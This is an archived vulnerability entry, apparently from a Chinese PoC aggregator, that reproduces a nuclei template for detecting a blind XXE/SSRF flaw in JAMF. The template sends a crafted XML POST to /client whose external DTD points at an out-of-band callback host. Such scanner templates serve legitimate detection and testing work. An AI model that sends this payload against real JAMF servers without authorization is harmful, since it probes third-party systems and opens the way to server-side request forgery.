---
title: 'jamf-blind-xxe: JAMF Blind XXE / SSRF'
cve: ''
severity: 中危
type: ''
vendor: ''
product: JAMF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-blind-xxe.yaml
biupoc_url: https://poc.biu.life/ti/_0Y2mLmx4X9ACL17PpvQ85S5D0z9x_2-scYal82_xPybTg8NikXm4_nHOxXFP3sX7uX6APzVdtnyxg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-blind-xxe.yaml
- https://www.assetnote.io/resources/research/discovering-full-read-ssrf-in-jamf-cve-2021-39303-cve-2021-40809
- https://nvd.nist.gov/vuln/detail/CVE-2021-39303
- https://nvd.nist.gov/vuln/detail/CVE-2021-40809
- https://viz.greynoise.io/tags/jamf-blind-xxe-ssrf-injection-attempt
- https://s4e.io/tools/jamf-xml-external-entity-xxe
- https://blog.assetnote.io/2021/11/30/jamf-ssrf/
- https://portswigger.net/web-security/xxe/blind
---

# jamf-blind-xxe: JAMF Blind XXE / SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_0Y2mLmx4X9ACL17PpvQ85S5D0z9x_2-scYal82_xPybTg8NikXm4_nHOxXFP3sX7uX6APzVdtnyxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：JAMF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Blind XXE / SSRF exists in JAMF which is a company that provides enterprise-level software solutions for managing and securing Apple devices in organizations.

## PoC

```yaml
id: jamf-blind-xxe

info:
  name: JAMF Blind XXE / SSRF
  author: pdteam
  severity: medium
  description: Blind XXE / SSRF exists in JAMF which is a company that provides enterprise-level software solutions for managing and securing Apple devices in organizations.
  reference:
    - https://www.synack.com/blog/a-deep-dive-into-xxe-injection/
  classification:
    cwe-id: CWE-611,CWE-918
  metadata:
    max-request: 1
  tags: xxe,ssrf,jamf,vuln

http:
  - raw:
      - |
        POST /client HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/xml

        <?xml version='1.0' encoding='UTF-8' standalone="no"?>
        <!DOCTYPE jamfMessage SYSTEM "http://{{interactsh-url}}/test.xml">
        <ns2:jamfMessage xmlns:ns3="http://www.jamfsoftware.com/JAMFCommunicationSettings" xmlns:ns2="http://www.jamfsoftware.com/JAMFMessage">
          <device>
            <uuid>&test;</uuid>
            <macAddresses />
          </device>
          <application>com.jamfsoftware.jamfdistributionserver</application>
          <messageTimestamp>{{unix_time()}}</messageTimestamp>
          <content xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:type="ns2:ResponseContent">
            <uuid>00000000-0000-0000-0000-000000000000</uuid>
            <commandType>com.jamfsoftware.jamf.distributionserverinventoryrequest</commandType>
            <status>
              <code>1999</code>
              <timestamp>{{unix_time()}}</timestamp>
            </status>
            <commandData>
              <distributionServerInventory>
                <ns2:distributionServerID>34</ns2:distributionServerID>
              </distributionServerInventory>
            </commandData>
          </content>
        </ns2:jamfMessage>

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "http"

      - type: word
        words:
          - "com.jamfsoftware.jss"
# digest: 490a0046304402200a9d5d3229ff747af4bd70081008e1b607407f9023acc973ea74809433097ac10220613234f137875f1fbe03fde1565d638c78872d19c6c5d607170d033d4dec8623:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jamf-blind-xxe-jamf-blind-xxe-ssrf.yaml`](../../pocs/2025/2025_jamf-blind-xxe-jamf-blind-xxe-ssrf.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-blind-xxe.yaml
- https://www.assetnote.io/resources/research/discovering-full-read-ssrf-in-jamf-cve-2021-39303-cve-2021-40809
- https://nvd.nist.gov/vuln/detail/CVE-2021-39303
- https://nvd.nist.gov/vuln/detail/CVE-2021-40809
- https://viz.greynoise.io/tags/jamf-blind-xxe-ssrf-injection-attempt
- https://s4e.io/tools/jamf-xml-external-entity-xxe
- https://blog.assetnote.io/2021/11/30/jamf-ssrf/
- https://portswigger.net/web-security/xxe/blind
